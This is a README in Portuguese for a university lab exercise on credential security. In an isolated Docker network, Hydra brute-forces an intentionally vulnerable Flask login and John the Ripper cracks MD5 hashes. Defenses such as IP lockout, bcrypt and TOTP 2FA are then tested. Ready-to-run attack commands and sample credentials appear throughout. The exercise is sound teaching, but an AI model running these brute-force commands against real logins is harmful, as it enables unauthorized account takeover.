# 🔐 Segurança de Credenciais e Autenticação — Atividade Prática

> **Disciplina:** Segurança da Informação  
> **Instituição:** Instituto Federal do Triângulo Mineiro (IFTM)  
> **Ambiente:** Rede isolada (Docker / VMs em modo Host-only)  
> ⚠️ **Este repositório é exclusivamente para fins educacionais em laboratório controlado.**

---

## 📋 Sumário

1. [Objetivos](#-objetivos)
2. [Arquitetura do Ambiente](#-arquitetura-do-ambiente)
3. [Pré-requisitos](#-pré-requisitos)
4. [Estrutura do Repositório](#-estrutura-do-repositório)
5. [Fase 1 — Simulação de Ataque](#-fase-1--simulação-de-ataque)
6. [Fase 2 — Mecanismos de Defesa](#-fase-2--mecanismos-de-defesa)
7. [Resultados Observados](#-resultados-observados)
8. [Demonstração em Vídeo](#-demonstração-em-vídeo)
9. [Considerações Éticas e Legais](#-considerações-éticas-e-legais)

---

## 🎯 Objetivos

| Objetivo | Descrição |
|---|---|
| **Compreender vulnerabilidades** | Identificar fragilidades em autenticações sem rate limiting e hashes fracos |
| **Executar simulação controlada** | Realizar ataques de Brute Force e Dictionary Attack em ambiente isolado |
| **Implementar defesas** | Configurar bloqueio por IP e 2FA/MFA com TOTP |
| **Comparar eficácia** | Medir e documentar o impacto de cada camada de segurança |

---

## 🏗 Arquitetura do Ambiente

```
┌─────────────────────────────────────────────────────────┐
│               Rede Isolada: 172.28.0.0/24               │
│                                                         │
│  ┌─────────────────┐      ┌─────────────────────────┐  │
│  │  ATACANTE       │      │  ALVOS                  │  │
│  │  Kali Linux     │─────▶│  :5000 — Vulnerável     │  │
│  │  172.28.0.100   │      │  :5001 — Seguro + 2FA   │  │
│  │                 │      │  172.28.0.10 / .11      │  │
│  │  • Hydra        │      │                         │  │
│  │  • John TR      │      │  • Flask + Python 3.12  │  │
│  └─────────────────┘      └─────────────────────────┘  │
│                                                         │
│  ⛔ SEM acesso à internet — totalmente isolado           │
└─────────────────────────────────────────────────────────┘
```

---

## 🔧 Pré-requisitos

### Opção A — Docker (recomendado)
```bash
docker --version        # ≥ 24.x
docker compose version  # ≥ 2.x
```

### Opção B — Máquinas Virtuais
- **Máquina Atacante:** Kali Linux 2024.x (Host-only adapter)
- **Máquina Alvo:** Ubuntu 22.04 LTS (Host-only, mesmo segmento)
- **Ferramentas:** Hydra ≥ 9.5, John the Ripper (jumbo), Python 3.12

### Dependências Python (apps)
```bash
pip install -r requirements.txt
```

---

## 📁 Estrutura do Repositório

```
.
├── app_vulneravel.py          # App Flask INTENCIONALMENTE vulnerável (Fase 1)
├── app_segura.py              # App Flask com bloqueio + 2FA (Fase 2)
├── requirements.txt           # Dependências Python
├── docker-compose.yml         # Orquestração do ambiente de lab
├── Dockerfile.app             # Imagem das aplicações Flask
│
├── scripts/
│   ├── ataque_hydra.sh        # Automação do ataque com Hydra
│   ├── crack_john.sh          # Quebra de hashes com John the Ripper
│   └── gerar_hashes.py       # Gera hashes MD5 para demonstração
│
├── wordlists/
│   ├── mini_wordlist.txt      # Wordlist pequena (demos rápidas)
│   └── usuarios.txt           # Lista de usuários para ataque
│
└── logs_exemplo/
    ├── logs_vulneravel_exemplo.log   # Logs do app vulnerável
    └── logs_segura_exemplo.log       # Logs mostrando bloqueio de IP
```

---

## ⚔️ Fase 1 — Simulação de Ataque

### 1.1 Iniciar o ambiente

```bash
# Subir os containers
docker compose up --build -d

# Verificar status
docker compose ps

# Acessar o container atacante
docker exec -it atacante-kali bash
```

### 1.2 Verificar o alvo (reconhecimento)

```bash
# Inspecionar o formulário de login
curl -s http://172.28.0.10:5000/login | grep -i "name="

# Testar manualmente um login
curl -s -X POST http://172.28.0.10:5000/login \
  -d "usuario=admin&senha=teste" | grep -i "inválid\|sucesso"
```

### 1.3 Quebra de hashes com John the Ripper

```bash
# Gerar arquivo de hashes (simula BD comprometido)
python3 scripts/gerar_hashes.py

# Executar o script de quebra
chmod +x scripts/crack_john.sh
./scripts/crack_john.sh
```

**Resultado esperado:**
```
admin:admin123          → QUEBRADO em < 1s
joao:123456             → QUEBRADO em < 1s
maria:qwerty            → QUEBRADO em < 1s
pedro:pedro2024         → QUEBRADO em ~ 3s
gestor:empresa@1        → QUEBRADO em ~ 8s
auditor:S3nh@F0rte!2024 → NÃO QUEBRADO (senha forte)
```

### 1.4 Brute Force com Hydra

```bash
# Executar script de ataque interativo
chmod +x scripts/ataque_hydra.sh
./scripts/ataque_hydra.sh

# Ou diretamente:
hydra -l admin -P wordlists/mini_wordlist.txt \
  172.28.0.10 \
  http-post-form \
  "/login:usuario=^USER^&senha=^PASS^:Usuário ou senha inválidos" \
  -V -f -t 8
```

**Saída típica do Hydra:**
```
[80][http-post-form] host: 172.28.0.10   login: admin   password: admin123
[STATUS] attack finished for 172.28.0.10 (valid pair found)
```

---

## 🛡️ Fase 2 — Mecanismos de Defesa

### 2.1 Arquitetura de defesa implementada

```
REQUEST ──▶ [1. Verificar bloqueio IP]
                    │ Bloqueado?
                    ├── SIM ──▶ HTTP 429 + mensagem de espera
                    └── NÃO ──▶ [2. Validar credenciais (bcrypt)]
                                        │ Corretas?
                                        ├── NÃO ──▶ Incrementar contador
                                        │              │ ≥ 3 falhas?
                                        │              ├── SIM ──▶ Bloquear IP 5 min
                                        │              └── NÃO ──▶ Retornar erro
                                        └── SIM ──▶ [3. Verificar TOTP 2FA]
                                                            │ Código válido?
                                                            ├── NÃO ──▶ Solicitar novamente
                                                            └── SIM ──▶ ✅ ACESSO CONCEDIDO
```

### 2.2 Iniciando a aplicação segura

```bash
# Via Docker (já incluído no docker-compose.yml)
# Acesse: http://172.28.0.11:5001/login

# Ou localmente:
python3 app_segura.py
# Acesse: http://127.0.0.1:5001/login
```

### 2.3 Configurando o 2FA (Google Authenticator)

1. Acesse `http://127.0.0.1:5001/login`
2. Entre com as credenciais: `admin` / `Admin@L4b$2024!`
3. Escaneie o **QR Code** exibido com o Google Authenticator
4. Digite o código de 6 dígitos gerado pelo app
5. Login concluído com 2FA ✅

### 2.4 Demonstrar a eficácia do bloqueio

```bash
# Tentar o mesmo ataque Hydra contra a app segura (porta 5001)
hydra -l admin -P wordlists/mini_wordlist.txt \
  172.28.0.11 \
  http-post-form \
  "/login:usuario=^USER^&senha=^PASS^:inválid" \
  -V -t 1 2>&1 | head -20

# Verificar IPs bloqueados:
curl http://127.0.0.1:5001/status/bloqueios
```

**Comportamento esperado:** Após 3 tentativas, todas as requisições retornam HTTP 429. O Hydra não consegue continuar o ataque.

### 2.5 Monitorar os logs em tempo real

```bash
# Terminal separado — observar bloqueios acontecendo
tail -f logs_segura.log
```

---

## 📊 Resultados Observados

| Cenário | Tempo até comprometimento | Credenciais descobertas |
|---|---|---|
| App Vulnerável — senha `admin123` | **< 2 segundos** | ✅ admin:admin123 |
| App Vulnerável — senha `empresa@1` | **~8 segundos** | ✅ gestor:empresa@1 |
| App Segura — bloqueio ativo | **~3 segundos (bloqueado)** | ❌ IP bloqueado por 5 min |
| App Segura — mesmo com senha correta | **N/A** | ❌ Necessário código TOTP |
| Senha forte `S3nh@F0rte!2024` | **Não quebrada** | ❌ Resistiu à wordlist |

### Análise

A implementação das três camadas de defesa torna o ataque de força bruta **inviável na prática**:

1. **Bcrypt com salt:** Mesmo que o banco seja comprometido, a quebra de um hash bcrypt de força 12 leva anos em hardware convencional, ao contrário do MD5 que é quebrado em milissegundos.

2. **Bloqueio por IP:** Com o limite de 3 tentativas e 5 minutos de bloqueio, um atacante precisaria de aproximadamente **3,8 anos** para testar a rockyou.txt completa (14 milhões de senhas), tornando a abordagem impraticável.

3. **TOTP 2FA:** Mesmo que as credenciais sejam comprometidas por outros meios (phishing, leak de banco), o atacante ainda precisaria do dispositivo físico do usuário para gerar o código OTP válido por 30 segundos.

---

## 🎥 Demonstração em Vídeo

📺 **[Assistir no YouTube (não listado)](https://youtu.be/LINK_DO_VIDEO)**

**Estrutura do vídeo (≤ 5 min):**
- `0:00–0:30` — Apresentação do ambiente e objetivos
- `0:30–2:00` — **Fase 1:** Ataque bem-sucedido contra app vulnerável (Hydra + John the Ripper)
- `2:00–3:30` — **Fase 2:** Demonstração do bloqueio de IP e 2FA impedindo o ataque
- `3:30–5:00` — Análise comparativa dos logs e conclusões

---

## ⚖️ Considerações Éticas e Legais

> **As técnicas demonstradas neste repositório são para uso estritamente educacional.**

- Todo o ambiente é **isolado da internet** e de redes de produção
- Nenhum sistema real ou de terceiros foi utilizado como alvo
- A execução de ataques de força bruta contra sistemas sem autorização é **crime** no Brasil, tipificado na **Lei nº 12.737/2012** (Lei Carolina Dieckmann) e no **Art. 154-A do Código Penal**, podendo resultar em detenção de 3 meses a 2 anos e multa
- Profissionais de segurança realizam testes de penetração mediante **contrato formal** e autorização escrita (escopo definido)

---

*Repositório criado para a disciplina de Segurança da Informação — IFTM*
